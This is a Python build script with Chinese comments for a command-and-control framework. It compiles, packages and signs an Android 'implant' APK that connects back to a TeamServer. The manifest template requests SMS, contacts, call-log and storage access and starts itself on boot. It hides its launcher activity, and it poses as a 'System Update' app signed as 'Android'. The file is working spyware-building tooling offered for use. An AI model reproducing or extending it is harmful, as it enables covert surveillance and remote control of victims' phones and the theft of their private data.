# -*- coding: utf-8 -*-
"""Android 植入体生成器：javac → d8 → aapt2 → jar → zipalign → apksigner 全链。

为什么单独开一条轨
    Android 不能直接复用 C# / Python 轨：ART 不认 IL，也不带 CPython。
    但协议层是语言无关的字节流契约，所以把 purecrypto.py / codec.py /
    protocol.py 逐字节移植成 Crypto.java / Proto.java 之后，服务端一行代码
    都不用改，Windows 与 Android 植入体连同一个 TeamServer，同一张 sessions 表。

工具链要求（全部来自 Android SDK，不依赖 Gradle / Android Studio）
    build-tools/<ver>/aapt2.exe     资源编译 + 链接出 base APK
    build-tools/<ver>/d8.bat        .class → classes.dex
    build-tools/<ver>/zipalign.exe  4 字节对齐
    build-tools/<ver>/apksigner.bat v1/v2 签名
    platforms/android-<n>/android.jar  编译期 bootclasspath
    JDK 11+                          javac / keytool

为什么不用 Gradle
    Gradle 要联网拉 AGP 与依赖、要几十 GB 缓存、构建 3~10 分钟。
    这里 8 个 java 文件 + 一个 manifest，直接调 aapt2/d8 是 6 秒。

minSdk 21 的取舍
    ChaCha20-Poly1305 在 javax.crypto 里要 API 28，所以密码学自带纯实现
    （Crypto.java）。21 覆盖 Android 5.0 起的全部设备，代价只是握手时
    BigInteger 版 X25519 慢 3~8ms，每个会话只做两次，可忽略。
"""

import glob
import hashlib
import os
import secrets
import shutil
import subprocess
import tempfile

from .. import __version__

HERE = os.path.dirname(os.path.abspath(__file__))
# 本文件在 yitian/server/，Java 源在 yitian/android/java/yj/
JAVA_DIR = os.path.join(os.path.dirname(HERE), "android", "java", "yj")

# APK 签名密钥口令。不写死在源码里：仓库一旦进远端，口令就跟着走了。
#
# 取值顺序：
#   1) 环境变量 YJ_KS_PASS —— 发布构建必须显式给，否则换机器后 keystore
#      口令就对不上，旧 APK 无法覆盖安装；
#   2) 已存在 keystore 旁边的 .pass 文件 —— 首次生成时随机落盘，后续复用；
#   3) 都没有 → 现场生成 32 字节随机口令并落盘。
#
# 早先的实现是「路径哈希派生」：口令 = sha256(本文件所在目录)。同一台机器
# 上它是稳定的，所以 keystore 能复用，看起来没问题。但它等于把口令写成了
# 公开可推导的常量——任何人拿到这份源码，就知道任意部署路径下的 keystore
# 口令，进而能签出与官方 APK 同签名的包（可覆盖安装、可静默升级）。
# 现在改成真随机 + 落盘，口令不再从任何已知量推导出来。
KS_PASS = os.environ.get("YJ_KS_PASS") or ""
_KS_PASS_FILE = None

# SDK 探测顺序：先看环境变量，再看已知安装位置。
# 注意：aapt2 不支持中文路径，SDK 与本工程都必须放在纯 ASCII 路径下。
SDK_CANDIDATES = [
    os.environ.get("ANDROID_HOME", ""),
    os.environ.get("ANDROID_SDK_ROOT", ""),
    r"C:\yj_android\sdk",
    os.path.expanduser("~/AppData/Local/Android/Sdk"),
]

JAVA_HOME_CANDIDATES = [
    os.environ.get("JAVA_HOME", ""),
    r"C:\Program Files\Microsoft\jdk-17.0.18.8-hotspot",
    r"C:\Program Files\Java\jdk-17",
    r"C:\Program Files\Android\Android Studio\jbr",
]

# Adoptium / Temurin 的目录名带版本号，写不死，只能扫。
_JAVA_GLOBS = [
    r"C:\Program Files\Eclipse Adoptium\jdk-*",
    r"C:\Program Files\Java\jdk-*",
    r"C:\Program Files\Microsoft\jdk-*",
]

MANIFEST_TMPL = '''<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android" package="%(pkg)s" android:versionCode="%(ver_code)d" android:versionName="%(ver_name)s">

    <uses-sdk android:minSdkVersion="21" android:targetSdkVersion="33" />
    <uses-permission android:name="android.permission.INTERNET" />
    <uses-permission android:name="android.permission.ACCESS_NETWORK_STATE" />
    <uses-permission android:name="android.permission.RECEIVE_BOOT_COMPLETED" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE" />
    <uses-permission android:name="android.permission.FOREGROUND_SERVICE_DATA_SYNC" />
    <uses-permission android:name="android.permission.WAKE_LOCK" />
    <uses-permission android:name="android.permission.SCHEDULE_EXACT_ALARM" />
    <uses-permission android:name="android.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS" />
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.READ_CONTACTS" />
    <uses-permission android:name="android.permission.READ_CALL_LOG" />
    <uses-permission android:name="android.permission.READ_PHONE_STATE" />
    <uses-permission android:name="android.permission.READ_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.WRITE_EXTERNAL_STORAGE" />
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />

    <application android:label="%(label)s" android:allowBackup="false" android:usesCleartextTraffic="true" android:supportsRtl="true">

        <activity android:name="yj.Agent$Main" android:exported="true" android:theme="@android:style/Theme.NoDisplay" android:excludeFromRecents="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>

        <service android:name="yj.Agent$Svc" android:exported="false" android:foregroundServiceType="dataSync" />
        <service android:name="yj.Agent$GateJob" android:exported="false" android:permission="android.permission.BIND_JOB_SERVICE" />

        <receiver android:name="yj.Agent$Boot" android:exported="true" android:enabled="true">
            <intent-filter>
                <action android:name="android.intent.action.BOOT_COMPLETED" />
                <action android:name="android.intent.action.QUICKBOOT_POWERON" />
                <action android:name="android.intent.action.MY_PACKAGE_REPLACED" />
                <action android:name="android.intent.action.USER_PRESENT" />
            </intent-filter>
        </receiver>
        <receiver android:name="yj.Agent$Wake" android:exported="false">
            <intent-filter>
                <action android:name="yj.WAKE" />
            </intent-filter>
        </receiver>
        <receiver android:name="yj.UpdateReceiver" android:exported="false"><intent-filter><action android:name="yj.UPDATE_STATUS" /></intent-filter></receiver>
    </application>
</manifest>
'''

CFG_TMPL = '''package yj;

/**
 * 构建期生成，请勿手工编辑。
 * 所有参数都编译进常量池，APK 内不存在任何可读的明文配置文件。
 */
public final class Cfg {
    public static final String HOST = %(host)s;
    public static final int PORT = %(port)d;
    public static final String TRANSPORT = %(transport)s;

    public static int SLEEP_SEC = %(sleep)d;
    public static int JITTER_PCT = %(jitter)d;

    public static final int RECONNECT_MS = %(reconnect)d;
    public static final int CONNECT_TIMEOUT_MS = %(conn_timeout)d;
    public static final int READ_TIMEOUT_MS = %(read_timeout)d;

    public static final String SERVER_PUB_HEX = %(server_pub)s; public static final String SERVER_P256_PUB_HEX = %(server_p256_pub)s;
    public static final String BUILD_ID_HEX = %(build_id)s;
    public static final String BUILD_TOKEN_HEX = %(build_token)s;

    public static final String URI_POLL = %(uri_poll)s;
    public static final String USER_AGENT = %(user_agent)s;
    public static final String VER = %(ver)s;
}
'''

def _ver_code():
    """versionName 的整数形式：1.0.1 -> 10001，应用市场按它判断升级。"""
    try:
        parts = [int(x) for x in __version__.split("-")[0].split(".")[:3]]
        while len(parts) < 3:
            parts.append(0)
        return parts[0] * 10000 + parts[1] * 100 + parts[2]
    except Exception:
        return 1


def _find_sdk():
    for p in SDK_CANDIDATES:
        if not p:
            continue
        bt = os.path.join(p, "build-tools")
        if os.path.isdir(bt):
            vers = sorted(os.listdir(bt), reverse=True)
            for v in vers:
                if os.path.exists(os.path.join(bt, v, "aapt2.exe")):
                    return p, os.path.join(bt, v)
    return None, None


def _find_jdk():
    for p in JAVA_HOME_CANDIDATES:
        if not p:
            continue
        if os.path.exists(os.path.join(p, "bin", "javac.exe")):
            return p
    return None


def _java_major(jdk):
    """读 JDK 的 feature 版本号（8 / 11 / 17 / 21 …），读不出返回 0。"""
    rel = os.path.join(jdk, "release")
    try:
        with open(rel, "r", encoding="utf-8", errors="replace") as fh:
            for line in fh:
                line = line.strip()
                if line.startswith("JAVA_VERSION="):
                    v = line.split("=", 1)[1].strip().strip('"')
                    head = v.split(".")[0]
                    if head == "1":                      # 1.8.0_xxx 这种老写法
                        parts = v.split(".")
                        # parts[1] 不一定是数字：老 JDK 有 "1.8.0_202"、
                        # 也有厂商写 "1.8.0-internal"、"1.8.0_45-b18"。
                        # 裸 int() 会抛 ValueError，把 _jdk_major 整个打挂，
                        # Android 构建直接报「找不到 JDK」。
                        try:
                            return int(parts[1]) if len(parts) > 1 else 0
                        except ValueError:
                            return 0
                    return int(head) if head.isdigit() else 0
    except Exception:
        pass
    return 0


def _all_jdks():
    """列出所有可用 JDK，按版本号升序。"""
    seen, out = set(), []
    cands = [p for p in JAVA_HOME_CANDIDATES if p]
    for pat in _JAVA_GLOBS:
        try:
            cands += glob.glob(pat)
        except Exception:
            pass
    for p in cands:
        try:
            p = os.path.abspath(p)
        except Exception:
            continue
        if p in seen:
            continue
        if not os.path.exists(os.path.join(p, "bin", "javac.exe")):
            continue
        seen.add(p)
        out.append((_java_major(p), p))
    out.sort()
    return out


def _pick_toolchains():
    """挑一对 (javac 所在 JDK, 运行 d8 的 JDK)。

    为什么必须拆开，这是实测踩出来的，不是理论推测：

      · d8 8.2.2（build-tools 34.0.0）的 class 用新版字节码编译，
        JDK 8 跑它会直接 UnsupportedClassVersionError，所以跑 d8
        的 JDK 必须 >= 11。
      · 但 d8 8.2.2 解析不了 JDK 18+ javac 产出的 class：只要源码里有
        匿名内部类（Agent$1 / Cmd$1），就抛
            NullPointerException: Cannot invoke "String.length()"
            because "<parameter1>" is null
        编译阶段就崩，产物根本出不来。JDK 21 与 27 都复现，JDK 8 正常。

      结论：javac 用 <= 17 的 JDK，d8 用 >= 11 的 JDK。两个 JDK 不必是同一个。
      实测 JDK 8 javac + JDK 21 d8 可以正常出包（37259 B）。
    """
    jdks = _all_jdks()
    if not jdks:
        return None, None
    # javac：优先 8~17 里版本最高的；没有就退而取最低的那个（至少能编）
    javac = None
    for major, path in reversed(jdks):
        if 8 <= major <= 17:
            javac = (major, path)
            break
    if javac is None:
        javac = jdks[0]
    # d8 运行时：>= 11 里版本最低的（越新越容易有别的兼容问题）
    d8rt = None
    for major, path in jdks:
        if major >= 11:
            d8rt = (major, path)
            break
    if d8rt is None:
        d8rt = jdks[-1]
    return javac[1], d8rt[1]


def _q(s):
    """Java 字符串字面量转义。"""
    out = []
    for ch in s:
        if ch == "\\":
            out.append("\\\\")
        elif ch == '"':
            out.append('\\"')
        elif ch == "\n":
            out.append("\\n")
        elif ch == "\r":
            out.append("\\r")
        elif ch == "\t":
            out.append("\\t")
        elif ord(ch) < 0x20:
            out.append("\\u%04x" % ord(ch))
        else:
            out.append(ch)
    return '"' + "".join(out) + '"'


def _run(cmd, cwd=None, env=None):
    p = subprocess.run(cmd, cwd=cwd, capture_output=True, env=env)
    out = (p.stdout or b"").decode("utf-8", "replace")
    err = (p.stderr or b"").decode("utf-8", "replace")
    if p.returncode != 0:
        raise RuntimeError("命令失败 (%d): %s\n%s\n%s"
                           % (p.returncode, " ".join(cmd[:6]), out[-4000:], err[-4000:]))
    return out + err


def _jdk_env(jdk):
    """构造一个把 JAVA_HOME/PATH 指到指定 JDK 的环境。

    d8.bat 是个 .bat 包装器，它自己会读 JAVA_HOME 来决定用哪个 java.exe
    光在 Python 里把路径传进去没用，必须改子进程的环境变量。
    """
    env = dict(os.environ)
    env["JAVA_HOME"] = jdk
    binp = os.path.join(jdk, "bin")
    env["PATH"] = binp + os.pathsep + env.get("PATH", "")
    return env


def _ks_pass_for(path):
    """取（或生成）与指定 keystore 配套的口令。

    口令与 keystore 同目录、同名 + .pass 后缀。这样「换 keystore 就换口令」，
    不会出现「口令还在、keystore 换了」导致签不进去的情况。
    """
    global KS_PASS, _KS_PASS_FILE
    if KS_PASS:
        return KS_PASS
    if _KS_PASS_FILE and os.path.exists(_KS_PASS_FILE):
        with open(_KS_PASS_FILE, "r", encoding="utf-8") as fh:
            KS_PASS = fh.read().strip()
        if KS_PASS:
            return KS_PASS
    pf = path + ".pass"
    if os.path.exists(pf):
        with open(pf, "r", encoding="utf-8") as fh:
            KS_PASS = fh.read().strip()
        if KS_PASS:
            _KS_PASS_FILE = pf
            return KS_PASS
    # 真随机。token_urlsafe(24) 约 192 bit，keytool 接受任意可打印字符。
    KS_PASS = secrets.token_urlsafe(24)
    os.makedirs(os.path.dirname(pf) or ".", exist_ok=True)
    fd = os.open(pf, os.O_WRONLY | os.O_CREAT | os.O_TRUNC, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as fh:
        fh.write(KS_PASS)
    _KS_PASS_FILE = pf
    return KS_PASS


def ensure_debug_keystore(path=None):
    """生成/复用调试签名密钥。

    为什么必须签名：Android 7 起未签名的 APK 无法安装（v2 签名校验）。
    为什么复用同一个：不同密钥签的 APK 不能覆盖安装，测试时每次换 key
    就得先卸载旧版本，很烦。
    """
    path = path or os.path.join(os.path.dirname(os.path.dirname(HERE)), "android.jks")
    path = os.path.abspath(path)
    if os.path.exists(path):
        return path
    jdk = _find_jdk()
    if not jdk:
        jdk, _d8 = _pick_toolchains()
    if not jdk:
        raise RuntimeError("未找到 JDK，无法生成签名密钥")
    keytool = os.path.join(jdk, "bin", "keytool.exe")
    os.makedirs(os.path.dirname(path) or ".", exist_ok=True)
    pw = _ks_pass_for(path)
    _run([keytool, "-genkeypair", "-v",
          "-keystore", path, "-storepass", pw, "-keypass", pw,
          "-alias", "yj", "-keyalg", "RSA", "-keysize", "2048",
          "-validity", "10000", "-dname", "CN=System Update, OU=OTA, O=Android, C=US"])
    return path


def build_apk(server, spec_dict, spec_obj=None):
    """编译一个 Android 植入体 APK。

    spec_dict 支持与其它轨一致的字段（name/host/port/transport/sleep/jitter/
    uri_poll/user_agent），额外支持:
        pkg     包名，默认 com.android.systemupdate
        label   桌面显示名，默认「系统更新」
    """
    sdk, bt = _find_sdk()
    if not sdk:
        raise RuntimeError("未找到 Android SDK（需 build-tools + platforms）")
    jdk, d8_jdk = _pick_toolchains()
    if not jdk:
        raise RuntimeError("未找到 JDK（需 javac + keytool）")
    if not d8_jdk:
        raise RuntimeError("未找到可运行 d8 的 JDK（需 11+）")

    from ..common.config import BuildSpec
    if isinstance(spec_obj, BuildSpec):
        spec = spec_obj
    else:
        spec = BuildSpec(server_pub=server.server_pub, **{
            k: v for k, v in spec_dict.items()
            if k in ("name", "host", "port", "transport", "mode", "sleep", "jitter",
                     "uri_poll", "user_agent", "kill_date", "debug",
                     "build_id", "build_token")})

    transport = spec.transport
    if transport not in ("tcp", "http", "https"):
        raise RuntimeError("Android 轨只支持 tcp / http / https（DNS 隧道在移动网络收益低）")
    # beacon 语义只对 http/https 成立：tcp 是长连接，天然就是 session 模式
    if transport == "tcp" and spec.mode == "beacon":
        transport = "http"

    pkg = (spec_dict.get("pkg") or "com.android.systemupdate").strip()
    label = (spec_dict.get("label") or "系统更新").strip()

    platforms = os.path.join(sdk, "platforms")
    api_dir = None
    for v in sorted(os.listdir(platforms), reverse=True):
        if os.path.exists(os.path.join(platforms, v, "android.jar")):
            api_dir = os.path.join(platforms, v)
            break
    if not api_dir:
        raise RuntimeError("未找到 platforms/android-*/android.jar")
    android_jar = os.path.join(api_dir, "android.jar")

    out_dir = os.path.join(os.path.dirname(server.cfg.path), "payloads")
    os.makedirs(out_dir, exist_ok=True)
    out_apk = os.path.join(out_dir, spec.name + ".apk")

    tmp = tempfile.mkdtemp(prefix="yjad_")
    try:
        # ---- 1) 生成 Cfg.java ----
        cfg_src = CFG_TMPL % {
            "host": _q(spec.host),
            "port": int(spec.port),
            "transport": _q(transport),
            "sleep": int(spec.sleep),
            "jitter": int(spec.jitter),
            "reconnect": 15000,
            "conn_timeout": 20000,
            "read_timeout": 25000,
            "server_pub": _q(spec.server_pub.hex()), "server_p256_pub": _q(getattr(server, "server_p256_pub", b"").hex()),
            "build_id": _q(spec.build_id.hex()),
            "build_token": _q(spec.build_token.hex()),
            "uri_poll": _q(spec.uri_poll),
            "user_agent": _q(spec.user_agent),
            "ver": _q("%s-java" % __version__),
        }
        src_dir = os.path.join(tmp, "src", "yj")
        os.makedirs(src_dir, exist_ok=True)
        for fn in os.listdir(JAVA_DIR):
            if fn.endswith(".java") and not fn.startswith("CryptoSelfTest"):
                shutil.copy2(os.path.join(JAVA_DIR, fn), os.path.join(src_dir, fn))
        with open(os.path.join(src_dir, "Cfg.java"), "w",
                  encoding="utf-8", newline="\n") as fh:
            fh.write(cfg_src)

        # ---- 2) javac ----
        cls_dir = os.path.join(tmp, "classes")
        os.makedirs(cls_dir, exist_ok=True)
        javac = os.path.join(jdk, "bin", "javac.exe")
        srcs = [os.path.join(src_dir, f) for f in os.listdir(src_dir) if f.endswith(".java")]
        _run([javac, "-encoding", "UTF-8", "-source", "8", "-target", "8",
              "-bootclasspath", android_jar, "-classpath", android_jar,
              "-nowarn", "-d", cls_dir] + srcs)

        # ---- 3) d8 → classes.dex ----
        d8 = os.path.join(bt, "d8.bat")
        classes = []
        for root, _dirs, files in os.walk(cls_dir):
            for f in files:
                if f.endswith(".class"):
                    classes.append(os.path.join(root, f))
        _run([d8, "--min-api", "21", "--output", tmp] + classes,
             env=_jdk_env(d8_jdk))
        dex = os.path.join(tmp, "classes.dex")
        if not os.path.exists(dex):
            raise RuntimeError("d8 未产出 classes.dex")

        # ---- 4) aapt2 编译资源 + 链接 ----
        # 无 res/ 时 aapt2 仍需要 -I android.jar；--min-sdk-version 决定
        # manifest 里 uses-sdk 的最终值（aapt2 会覆盖）。
        manifest = os.path.join(tmp, "AndroidManifest.xml")
        with open(manifest, "w", encoding="utf-8", newline="\n") as fh:
            fh.write(MANIFEST_TMPL % {
                "pkg": pkg,
                "ver_code": _ver_code(),
                "ver_name": __version__,
                "label": label,
            })
        base_apk = os.path.join(tmp, "base.apk")
        aapt2 = os.path.join(bt, "aapt2.exe")
        _run([aapt2, "link", "-o", base_apk, "-I", android_jar,
              "--manifest", manifest, "--min-sdk-version", "21",
              "--target-sdk-version", "33", "--auto-add-overlay"])

        # ---- 5) 把 classes.dex 塞进 APK ----
        # 用 jar uf 而不是 zipfile：jar 会保持条目顺序，且不重写已压缩条目。
        jar = os.path.join(jdk, "bin", "jar.exe")
        _run([jar, "uf", base_apk, "-C", tmp, "classes.dex"])

        # ---- 6) zipalign（4 字节，v2 签名前必须做） ----
        aligned = os.path.join(tmp, "aligned.apk")
        _run([os.path.join(bt, "zipalign.exe"), "-f", "4", base_apk, aligned])

        # ---- 7) 签名 ----
        ks = ensure_debug_keystore()
        pw = _ks_pass_for(ks)
        apksigner = os.path.join(bt, "apksigner.bat")
        _run([apksigner, "sign", "--ks", ks, "--ks-pass", "pass:" + pw,
              "--key-pass", "pass:" + pw, "--ks-key-alias", "yj",
              "--v1-signing-enabled", "true", "--v2-signing-enabled", "true",
              "--out", out_apk, aligned], env=_jdk_env(d8_jdk))

        with open(out_apk, "rb") as fh:
            raw = fh.read()

    finally:
        shutil.rmtree(tmp, ignore_errors=True)

    server.register_build(spec.build_id, spec.build_token, {
        "name": spec.name, "transport": transport, "mode": spec.mode,
        "host": spec.host, "port": spec.port,
        "build_token": spec.build_token.hex(), "lang": "java", "platform": "android",
        "path": out_apk, "sha256": hashlib.sha256(raw).hexdigest(),
    })

    # 记下真实体积，控制台与说明书上的数字读这里，不再手写
    try:
        from ..common import sizes
        sizes.record(server.cfg, "apk", len(raw))
    except Exception:
        pass

    return {
        "name": spec.name,
        "path": out_apk,
        "size": len(raw),
        "sha256": hashlib.sha256(raw).hexdigest(),
        "build_id": spec.build_id.hex(),
        "transport": transport,
        "mode": spec.mode,
        "lang": "java",
        "platform": "android",
        "pkg": pkg,
        "label": label,
        "sdk": sdk,
        "build_tools": bt,
        "log": "",
    }
